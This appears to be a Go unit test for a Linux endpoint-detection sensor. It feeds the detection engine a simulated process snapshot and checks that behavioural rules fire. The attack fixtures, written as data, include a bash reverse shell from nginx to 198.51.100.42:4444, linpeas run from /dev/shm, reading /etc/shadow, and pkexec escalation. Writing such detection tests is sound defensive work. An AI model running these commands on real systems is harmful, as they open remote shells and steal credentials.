package detector

import (
	"testing"

	"github.com/AlexChambless-SW/linux-edr-sensor/internal/collector"
)

func TestBehavioralDetectionRules(t *testing.T) {
	eng := NewEngine()

	procs := map[int]*collector.ProcessEvent{
		// Benign developer build process (should trigger 0 alerts)
		10: {
			PID:        10,
			PPID:       1,
			ParentName: "systemd",
			Name:       "go",
			Cmdline:    "go test ./...",
			ExePath:    "/usr/local/go/bin/go",
			UID:        1000,
			EUID:       1000,
		},
		// Web server parent (UID 33 = www-data)
		20: {
			PID:        20,
			PPID:       1,
			ParentName: "systemd",
			Name:       "nginx",
			Cmdline:    "nginx: worker process",
			ExePath:    "/usr/sbin/nginx",
			UID:        33,
			EUID:       33,
		},
		// Attack 1 & 2: nginx spawning interactive reverse shell
		21: {
			PID:        21,
			PPID:       20,
			ParentName: "nginx",
			Name:       "bash",
			Cmdline:    "bash -i >& /dev/tcp/198.51.100.42/4444 0>&1",
			ExePath:    "/usr/bin/bash",
			UID:        33,
			EUID:       33,
		},
		// Attack 3: Dropper executed from /dev/shm
		30: {
			PID:        30,
			PPID:       21,
			ParentName: "bash",
			Name:       "linpeas.sh",
			Cmdline:    "/dev/shm/linpeas.sh",
			ExePath:    "/dev/shm/linpeas.sh",
			UID:        33,
			EUID:       33,
		},
		// Attack 4: Credential harvesting
		31: {
			PID:        31,
			PPID:       21,
			ParentName: "bash",
			Name:       "cat",
			Cmdline:    "cat /etc/shadow",
			ExePath:    "/usr/bin/cat",
			UID:        33,
			EUID:       33,
		},
		// Attack 5: Privilege escalation from UID 33 -> EUID 0
		32: {
			PID:        32,
			PPID:       21,
			ParentName: "bash",
			Name:       "pkexec",
			Cmdline:    "/usr/bin/pkexec /bin/sh",
			ExePath:    "/usr/bin/pkexec",
			UID:        33,
			EUID:       0,
		},
	}

	alerts := eng.EvaluateSnapshot(procs)

	foundRules := make(map[string]bool)
	for _, a := range alerts {
		if a.Process.PID == 10 {
			t.Fatalf("false positive triggered on benign process PID 10: %+v", a)
		}
		foundRules[a.RuleID] = true
	}

	expectedRules := []string{"EDR-001", "EDR-002", "EDR-003", "EDR-005", "EDR-006"}
	for _, ruleID := range expectedRules {
		if !foundRules[ruleID] {
			t.Errorf("expected rule %s to trigger, but it did not", ruleID)
		}
	}
}